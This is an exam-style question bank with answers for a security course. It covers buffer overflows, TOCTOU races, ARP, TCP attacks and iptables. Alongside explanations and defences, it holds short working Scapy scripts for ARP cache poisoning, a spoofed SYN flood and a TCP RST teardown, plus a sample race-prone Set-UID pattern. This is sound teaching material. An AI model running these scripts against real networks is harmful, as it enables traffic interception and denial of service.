# Final Exam, Questions & Answers

Full exam-style question bank with worked answers, covering all five topics. Drawn from the released sample and the peer study guides. Companion to the quick notes.

## Buffer Overflow

**Q1. In which memory segments do these variables live?**

```c
int i = 0;
void func(char *str) {
    char *ptr = malloc(sizeof(int));
    char buf[1024];
    int j;
    static int y;
}
```

- `i` — initialized global → **Data** (.data)
- `ptr` — the pointer variable itself → **Stack**; the block it points to → **Heap**
- `buf` — **Stack**
- `j` — **Stack**
- `y` — uninitialized static → **BSS**
- `str` (parameter) — **Stack**

*Rule: globals/statics split by Data (non-zero initial value) vs BSS (zero/uninitialized); locals and params on the stack; `malloc`/`new` on the heap.*

**Q2. Why does a buffer overflow occur?**

A write stores more bytes than the destination buffer holds — usually because the code never checks the input length or uses an unbounded API like `strcpy`/`gets`. The extra bytes spill into adjacent memory.

**Q3. Stack-based vs heap-based overflow?**

Stack overflow overruns a local buffer and can reach the **saved return address**, so it often hijacks control flow. Heap overflow corrupts **heap metadata or adjacent objects**, usually data (control only via things like overwritten function pointers).

**Q4. What is a return address, and why is it security-sensitive?**

The address execution jumps back to when the current function returns, saved on the stack. If an overflow overwrites it, the attacker chooses where the CPU goes next — that is how injected code gets run.

**Q5. What is a stack canary?**

A known guard value placed **between the buffer and the saved return address**. The function checks it right before returning; if an overflow changed it, the program aborts instead of returning into attacker data.

**Q6. How does ASLR make exploitation harder?**

It randomizes the base of the stack, heap, and libraries each run, so the attacker can't predict the address to put in the return-address field. A hardcoded guess lands on garbage and crashes. *32-bit entropy is low enough to brute-force; 64-bit is not.*

**Q7. What is NX / DEP?**

NX (No-eXecute) / DEP marks the stack and heap **non-executable**, so shellcode injected there won't run. Bypassed by code-reuse attacks (return-to-libc, ROP) that run existing executable code instead.

**Q8. Compare stack canary, ASLR and NX.**

Canary **detects** stack overwrites before return; ASLR **hides** addresses; NX **blocks** execution of injected code. All three only contain overflow; none stops the out-of-bounds write itself. Strongest used together.

**Q9. What is a NOP sled?**

A run of no-op instructions before the shellcode. You don't know the exact landing address, so you point the return address anywhere in the sled; execution slides down the NOPs into the shellcode.

**Q10. Smallest value you can put in the return-address field?**

The **start address of the buffer** — the lowest address of your NOP sled. The return address must land inside your injected sled/shellcode; the buffer's start is the lowest such address. Anything smaller falls below the buffer into other stack data and crashes.

**Q11. Why can't the attack string contain a zero byte?**

`strcpy` stops copying at the first `\0`, so a null byte truncates the payload before the return address is reached.

**Q12. Vulnerability vs exploit vs attack?**

Vulnerability = the **flaw**; exploit = the **technique or code** that uses it; attack = **running** that exploit against a target.

**Q13. Why are functions like `gets()` unsafe?**

`gets()` takes no destination size, so it can't stop input from running past the buffer. It was removed from the C standard; use `fgets()` with a size.

**Q14. Is `strcpy()` always unsafe?**

No — safe when the source length is **provably bounded** by the destination. Unsafe on attacker-controlled input, where it copies until a `\0` with no capacity check.

**Q15. Segmentation fault vs buffer overflow?**

A buffer overflow is an out-of-bounds read/write (the bug). A segfault is the OS killing a process for an invalid memory access (one possible symptom). An overflow may segfault, or may silently corrupt data.

**Q16. Does NX prevent buffer overflow?**

No. NX only stops execution from data pages; the out-of-bounds write still happens, and data corruption or ROP can still work.

**Q17. Does ASLR guarantee a program can't be exploited?**

No. It raises the cost of guessing addresses, but info leaks, low entropy, or repeated attempts can defeat it.

**Q18. First syscall in Set-UID shellcode, and why?**

`setuid(0)`. A Set-UID-root program may have dropped its root privilege to the real UID; calling `setuid(0)` first restores full root before launching the shell.

## Race Condition (TOCTOU)

**Q19. Does this Set-UID program have a race condition? How many races must the attacker win?**

If it uses check-then-use on the **same path** — `access(path, ...)` (or `stat`) then `open(path, ...)` — then **yes**, it's a TOCTOU bug. The window is between check and use; the attacker points the name at a harmless file for the check, then swaps it to a protected file (e.g. `/etc/passwd`) before the open. The attacker must win **one** race per attempt, but can retry endlessly, so once is enough.

```c
/* vulnerable pattern */
if (access(filename, W_OK) == 0) {       /* check: on the path */
    int fd = open(filename, O_WRONLY);   /* use: path may have changed */
    write(fd, data, len);
}
```

**Q20. What is a race condition?**

The outcome of two or more operations on shared state depends on their timing or order. Interleave them differently and you get a different, often unintended, result.

**Q21. What does TOCTOU stand for?**

Time-Of-Check to Time-Of-Use — a specific race where a resource is checked, then used, and it changes in the gap between.

**Q22. Why are Set-UID programs attractive targets?**

They run with the owner's (often root's) privilege. Win a race in one and you get it to do a privileged action — write or open a file as root — on a resource you control.

**Q23. What is a symbolic link, and why does it matter here?**

A filesystem object that points to another path. The attacker makes the checked name a symlink and re-points it between check and use, so the privileged program follows it to a file it would never have passed the check on.

**Q24. Race condition vs TOCTOU?**

Race condition is the general category of timing-dependent flaws; TOCTOU is one specific form: check-then-use on a resource that can change in between.

**Q25. Why does running the attack in a loop help?**

The window is tiny. Looping fires millions of swap attempts, so eventually one lands inside the window and wins.

**Q26. What is an atomic operation?**

One that completes as a single indivisible step — no other process can observe or change the state midway. It removes the gap a TOCTOU attacker needs.

**Q27. How can race conditions be prevented?**

Operate on the **file descriptor** (open once, then `fstat`/`fchmod` on the fd), use atomic calls, drop privilege (`seteuid`) before touching user files, apply the check to the exact object you'll use, and least privilege overall.

**Q28. Why is checking by path weaker than checking an open fd?**

A path is just a name that can resolve to different objects over time. An fd refers to the object already opened — swapping the name afterward doesn't change what the fd points to.

**Q29. What is a critical section?**

The part of the code that touches shared state and must be protected so concurrent execution can't interleave into an inconsistent result.

**Q30. Does a lock always solve TOCTOU?**

No. An advisory lock only works if every actor honors it; the attacker's program need not. Locking your own code doesn't stop another process renaming a path.

**Q31. Does the attacker's own symlink swap have a race?**

Yes. The obvious `unlink()` then `symlink()` leaves the name missing for an instant, and in a sticky-bit `/tmp` you can't delete the file the victim just created. Make the swap atomic too with `renameat2(old, new, RENAME_EXCHANGE)`, which trades two names in one step.

## MAC & ARP

**Q32. Why do we need the ARP protocol?**

On a LAN, IP packets ride inside Ethernet frames addressed by **MAC**. A host knows the destination **IP** but needs its **MAC** to build the frame. ARP resolves an IP to the MAC that owns it locally.

**Q33. Describe the ARP request/reply process.**

(1) Check the cache. (2) If no entry, **broadcast** "who has this IP?" (3) The host owning that IP **unicasts** a reply "that's me, here's my MAC." (4) The sender caches the mapping.

**Q34. The four address fields in an ARP message?**

Sender Hardware Address (sender MAC), Sender Protocol Address (sender IP), Target Hardware Address (target MAC), Target Protocol Address (target IP).

**Q35. 10.8.8.5/24 pings 10.8.8.8 (same subnet → direct). Fields in the ARP request?**

| Field | Value |
| :--- | :--- |
| Sender MAC (SHA) | MAC of 10.8.8.5 (real) |
| Sender IP (SPA) | 10.8.8.5 |
| Target MAC (THA) | 00:00:00:00:00:00 (unknown — what we ask for) |
| Target IP (TPA) | 10.8.8.8 |

*The Ethernet frame's destination is broadcast `ff:ff:ff:ff:ff:ff`, but the target-MAC field inside the ARP payload is all zeros.*

**Q36. What if the target is outside the local subnet?**

The host sends the packet to its **default gateway** and ARPs for the **gateway's** MAC, not the remote host's — the remote host isn't on the local segment.

**Q37. Code snippet to spoof an ARP reply and poison the cache of 10.8.8.5 (same LAN).**

```python
from scapy.all import ARP, Ether, sendp

eth = Ether(dst="<victim 10.8.8.5 MAC>")    # frame to the victim
arp = ARP(op=2,                   # 2 = ARP reply
          psrc="10.8.8.8",        # IP we impersonate (gateway/peer)
          hwsrc="<attacker MAC>", # the lie: 10.8.8.8 -> our MAC
          pdst="10.8.8.5",        # victim IP
          hwdst="<victim MAC>")
sendp(eth/arp, iface="eth0")      # resend every ~2s to keep it poisoned
```

`op=2` makes it a reply; the victim caches `10.8.8.8 → attacker MAC`, so its traffic for that IP comes to you.

**Q38. What is ARP spoofing?**

Sending forged ARP messages that bind an IP to the wrong (attacker's) MAC, so victims send that IP's traffic to the attacker.

**Q39. What is ARP cache poisoning?**

The **result** of spoofing: false IP→MAC entries sitting in a victim's cache.

**Q40. ARP spoofing vs poisoning?**

Spoofing = **sending** the forged reply; poisoning = the **bad entry** it leaves in the cache. Often used interchangeably.

**Q41. How does ARP poisoning enable a MITM attack?**

Poison **both** hosts so each thinks the other's IP is at your MAC. Relay the traffic and you see (and can modify) the whole conversation.

**Q42. What is a gratuitous ARP?**

An unsolicited ARP announcement (op=2) about your own IP. Legit use: detect duplicate IPs / refresh caches. Attack use: push a forged mapping with no request needed.

**Q43. Forwarding on vs off during MITM?**

Kernel forwarding **on** = packets relay untouched, you only **observe**. **Off** + your own relay script = you hold each packet and can **modify** it. No relay at all = the victims lose connectivity (DoS, not MITM).

**Q44. How is ARP spoofing detected or prevented?**

Static ARP entries for critical hosts, Dynamic ARP Inspection (with DHCP snooping) on switches, watching for sudden mapping changes, and encryption so relayed traffic is useless.

**Q45. What is the ARP cache for?**

Stores recent IP→MAC mappings so a host needn't broadcast for every packet. Entries expire after a timeout.

**Q46. Does ARP cross routers?**

No. ARP broadcasts stay inside the local Layer-2 broadcast domain; a host only ARPs for its next hop.

**Q47. What if a valid cache entry already exists?**

The host uses it and sends no new request, unless it has expired or been invalidated.

## TCP Attacks

**Q48. Explain the TCP three-way handshake.**

Client sends **SYN**; server replies **SYN-ACK** (acknowledges the client's SYN, sends its own seq); client sends **ACK**. The connection is then established.

**Q49. What are TCP sequence and acknowledgment numbers?**

Seq marks the byte position of the data in the stream; ack is the next byte the receiver expects. SYN and FIN each consume one sequence number even though they carry no data.

**Q50. Ack arithmetic (worked).**

- Rule: ACK = **last in-order seq + data byte count**; SYN/FIN each add 1; a pure ACK adds nothing.
- 100 bytes from seq 1000, all arrive → ACK = **1100**.
- 250 bytes from seq 3000, in order → ACK = **3250**.
- SYN with seq 500 → server's SYN-ACK ack = **501**.
- SYN with seq 700 → SYN-ACK ack = **701**.
- Common mistake: adding 1 to every ACK — add the byte count; only SYN/FIN add the extra 1.

**Q51. What is a TCP SYN flood?**

A DoS that sends many SYNs without finishing the handshake. The server holds half-open connection state until each times out, exhausting the backlog so real clients can't connect.

**Q52. Spoof a SYN packet for a flood — live or dead source IP, and why?**

Use a **dead** (unreachable) source. A live host would get the server's SYN-ACK, see a connection it never opened, and send a **RST** — freeing the slot and undoing the flood. A dead address never answers, so the slot stays stuck in SYN_RECV.

```python
from scapy.all import IP, TCP, send
from random import randint
pkt = IP(src="1.2.3.4", dst="10.9.0.5") / TCP(sport=randint(1024,65535),
         dport=23, flags="S", seq=randint(0, 2**32-1))
send(pkt, loop=1, verbose=0)   # fill the half-open (backlog) queue
```

**Q53. What are SYN cookies?**

A defense that encodes the half-open connection's state into the server's **initial sequence number** instead of allocating state per SYN. The state is rebuilt from the client's final ACK, so a flood of bare SYNs costs no memory.

**Q54. What is IP spoofing?**

Forging the source IP of a packet to hide the origin or impersonate another host. What it achieves is limited by where the return traffic goes and by ingress filtering.

**Q55. What is a TCP RST attack? Write a snippet.**

Sniff one packet of the target connection to learn the four-tuple and a valid sequence number, then send a spoofed RST to tear it down:

```python
from scapy.all import IP, TCP, send, sniff

def kill(p):
    ip, tcp = p[IP], p[TCP]
    rst = IP(src=ip.src, dst=ip.dst) / \
          TCP(sport=tcp.sport, dport=tcp.dport, flags="R", seq=tcp.seq)
    send(rst)

sniff(filter="tcp and host 10.9.0.5 and port 23", prn=kill, count=1)
```

*The RST only needs a seq inside the receiver's window. The TCP header is plaintext, so an on-path attacker can always reset a session — even SSH, since only the payload is protected, not the header.*

**Q56. What is TCP session hijacking? Which number must be exact, which loose?**

Injecting your own data into an established session by impersonating a participant. The injected packet's **sequence number must be exact** (where the receiver expects the next byte); the **ack only has to fall within the window**. You sniff the live connection to learn both. *Hijacking SSH fails because the payload is MAC-protected — forged data is rejected — though a plaintext-header RST still works.*

**Q57. Compare SYN flood and session hijacking.**

SYN flood attacks connection **setup** and threatens **availability** (resource exhaustion). Hijacking attacks an **established** session and threatens **integrity/confidentiality**.

**Q58. Why is off-path spoofing hard today?**

Initial sequence numbers are randomized, so an attacker who can't sniff must guess a 32-bit number to inject valid segments.

**Q59. What is packet sniffing? Can it read HTTPS passwords?**

Capturing traffic off the wire (needs promiscuous mode / a tap or poisoned switch). On encrypted traffic it exposes only metadata (IPs, ports, sizes) — **not** HTTPS plaintext.

**Q60. Why does encryption matter if packets can be sniffed?**

It makes captured bytes useless: the attacker gets ciphertext, not data, and can't forge accepted modifications.

**Q61. Compare TCP and UDP.**

TCP is connection-oriented, reliable, ordered (handshake, seq/ack, retransmit, flow control). UDP is connectionless, best-effort, lower overhead. TCP: HTTPS, SSH, email. UDP: DNS, streaming.

**Q62. The main TCP flags.**

**SYN** (open), **ACK** (acknowledge), **FIN** (graceful close), **RST** (abrupt reset), **PSH** (deliver to the app now), **URG** (urgent pointer valid).

**Q63. How are SYN floods mitigated?**

SYN cookies, rate limiting, SYN proxying, larger/tuned backlog, upstream DDoS protection, and monitoring for abnormal connection patterns.

## Firewalls (Netfilter / iptables)

**Q64. What is a firewall and why is it needed?**

It inspects traffic against a policy and allows or blocks it, limiting unauthorized access and unwanted communication into or out of a host or network.

**Q65. Stateless vs stateful firewall?**

Stateless judges each packet alone against the rules. Stateful tracks connection state (NEW/ESTABLISHED/RELATED) and decides using that context — so replies to allowed connections are handled by one rule.

**Q66. Explain `iptables -A INPUT -p tcp --dport 22 -j ACCEPT`.**

`-A INPUT` appends to the INPUT chain; `-p tcp` matches TCP; `--dport 22` matches destination port 22; `-j ACCEPT` accepts it. Net effect: allow inbound TCP to port 22 (SSH), subject to rule order.

**Q67. ACCEPT vs DROP vs REJECT.**

ACCEPT passes the packet. DROP discards it **silently** (sender waits/times out). REJECT discards it and **sends back an error** (ICMP unreachable or TCP RST).

**Q68. Two rules match (DROP port 80 then ACCEPT port 80) — which wins?**

The **first terminating match**, so DROP. Rules are read top-down; the later ACCEPT is never reached.

```
iptables -A INPUT -p tcp --dport 80 -j DROP     # wins
iptables -A INPUT -p tcp --dport 80 -j ACCEPT   # unreachable
```

**Q69. How would you permit incoming TCP to port 443?**

```
iptables -A INPUT -p tcp --dport 443 -j ACCEPT
```

Whether it suffices depends on the surrounding policy and ordering.

**Q70. How do you inspect existing rules?**

```
iptables -L -n -v
```

`-L` lists, `-n` skips name resolution, `-v` adds counters/detail.

**Q71. Firewall vs IDS?**

A firewall **enforces** a traffic policy (allow/deny). An IDS **detects and alerts** on suspicious activity; an IPS can also block.

**Q72. How can a firewall help against a SYN flood?**

Rate-limit or filter suspicious SYNs, track connection state, use SYN proxying, cap the backlog, and tie into upstream DDoS protection. Not enough alone against a large distributed flood.

**Q73. What is a default policy?**

The action a built-in chain takes when no rule matches. A `DROP` default gives deny-by-default, but then you must add explicit allow rules for needed traffic.

**Q74. Why is rule ordering important?**

An earlier terminating match decides the packet before later rules run. A broad DROP placed before a needed ACCEPT blocks legitimate traffic.

**Q75. INPUT vs FORWARD in a router?**

INPUT handles packets addressed to the machine itself; FORWARD handles packets routed **through** it to another host.

**Q76. Netfilter hook order?**

Forwarded packet: PREROUTING → FORWARD → POSTROUTING. Locally delivered: PREROUTING → INPUT. Locally generated out: OUTPUT → POSTROUTING.

**Q77. What does `NF_ACCEPT` mean inside a hook?**

Pass the packet to the **next** hook — not a final accept. `NF_DROP` is final.

**Q78. Why do two stateless allow rules leak, and the stateful fix?**

Return traffic has no matching allow, so you must open a wide hole for it. The stateful fix is one conntrack rule: `-m state --state ESTABLISHED,RELATED -j ACCEPT` covers every reply.

## Mixed Scenario Practice

**Q79. A program stores 100 bytes but accepts 150 bytes of input. Problem and two consequences?**

Buffer overflow. It can corrupt adjacent memory and crash, and under the right conditions overwrite control data (return address) to redirect execution.

**Q80. ASLR on, no stack canary — fully protected against stack overflow?**

No. ASLR only randomizes addresses; the out-of-bounds write still happens, and without a canary that specific overwrite isn't detected.

**Q81. A privileged app checks a file path then opens it later; the path is swapped in between. Name the flaw.**

TOCTOU — the checked path and the used path resolve to different objects because the name changed in the gap.

**Q82. A host wants to reach an IP on the same /24 but has no ARP entry. What happens?**

It broadcasts an ARP request for that IP, gets a unicast reply from the owner, and caches the mapping.

**Q83. A host wants to reach a destination outside its subnet. Which MAC does it need?**

The **default gateway's** MAC (next hop), not the remote host's.

**Q84. A device's ARP cache suddenly maps the gateway IP to an unfamiliar MAC. Suspect what?**

ARP spoofing / cache poisoning — after ruling out a legitimate network change.

**Q85. A server gets a flood of SYNs and many connections stay incomplete. Attack and one mitigation?**

TCP SYN flood; mitigate with SYN cookies (also rate limiting / filtering).

**Q86. A packet has RST set and matches an existing connection. Likely purpose?**

To force an immediate reset/teardown of that connection. A forged RST is disruptive if it passes the receiver's window check.

**Q87. A firewall has DROP for port 80 then ACCEPT for port 80. Which wins?**

The first terminating match — DROP. The ACCEPT is never reached.

**Q88. A workstation browses the web fine but inbound SSH fails. Which chain first?**

INPUT — the SSH packets are destined for the workstation itself. Also check the SSH service is listening.

**Q89. A host sniffs a shared LAN. Can it read HTTPS passwords automatically?**

No. It sees metadata; TLS protects the application content.

**Q90. A receiver gets 250 bytes from seq 3000, all in order. Expected ACK?**

3000 + 250 = **3250**.

**Q91. A client sends SYN with seq 700. Server's SYN-ACK ack number?**

**701** — SYN consumes one sequence number.

**Q92. A local pointer on the stack points to malloc()'d memory. Where are the pointer and the block?**

The pointer variable is on the **stack** (or a register); the allocated block is on the **heap**.

**Q93. Forged ARP replies arrive but the switch has Dynamic ARP Inspection with trusted bindings. Result?**

The switch drops ARP packets whose IP→MAC binding doesn't match the trusted table, so the forgery never reaches victims.

## Lab-specific notes

- **Smallest return-address value** is not a universal number — it depends on the exact lab, architecture, compiler flags and buffer layout. Derive it from the stated setup; for "Problem 4.8," use that handout's layout.
- **Why results differ between machines:** address layout, compiler version/flags, architecture, environment variables, stack limits, ASLR, and runtime libraries all vary. Reproduce the lab's stated config before comparing.
- **Documenting a SEED result:** state the environment and config, show the command/code, explain the output, tie it to the security concept, and note any assumptions or enabled protections.
